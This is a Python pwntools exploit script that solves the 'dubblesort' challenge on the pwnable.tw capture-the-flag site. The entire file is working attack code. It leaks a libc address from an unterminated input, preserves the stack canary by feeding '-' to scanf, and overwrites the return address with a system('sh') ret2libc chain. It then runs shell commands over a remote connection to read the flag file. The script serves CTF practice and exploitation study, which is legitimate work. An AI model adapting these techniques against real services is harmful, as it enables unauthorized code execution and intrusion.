from pwn import *

# to debug stack offsets is better to attach to ./dubblesort
# this invocation messes
#io = process(['./libc6_2.23-0ubuntu5_i386/lib/ld-linux.so.2',
#             '--library-path', './libc6_2.23-0ubuntu5_i386/lib/i386-linux-gnu', 
#              './dubblesort'])
io = remote("chall.pwnable.tw", 10101)
libc = ELF("./libc_32.so.6")

# the name is not filled with null-bytes, there are leaks

# --- remote ---
N = 0x1d
io.send(b"A"*N) ; io.recvuntil(b"A"*(N-1)) 
libc.address = u32(io.recv(4)) - 0x1b0000 - 0x41

# --- local ---
#N = 32
#io.send(b"A"*N) ; io.recvuntil(b"A"*N) 
#libc.address = u32(io.recv(4)) - 0x1b6601 

system = libc.sym['system'] 
sh_arr = libc.search(b"sh\x00")
binsh = next((sh for sh in sh_arr if sh > system), None)
assert binsh != None, "No valid sh string"
    
io.info("Libc base:  0x{:08x}".format(libc.address))
io.info("System:  0x{:08x}".format(system))
io.info("/bin/sh:  0x{:08x}".format(binsh))

io.sendline(b"35") ; io.recvuntil(b"number :")

# initial values <= canary value
payload = b"0\n" * 24
# scanf does NOT update the contents if it is not a valid number
# we need the canary to remain in place
payload += b"-\n" 
# 0xf7000000 <= any libc address
payload += b"4143972352\n" * (32 - 25)
# gadgets addresses >= canary value
payload += str(system).encode() + b"\n"
# binsh_addr > system_addr
payload += (str(binsh).encode() + b"\n") * 2
io.send(payload) ; io.recvuntil(b"Result :\n")

#io.interactive()
io.sendline(b"id ; cat /home/dubblesort/flag")
io.recvuntil(b"FLAG")
io.success(f"FLAG{io.recv().decode()}")
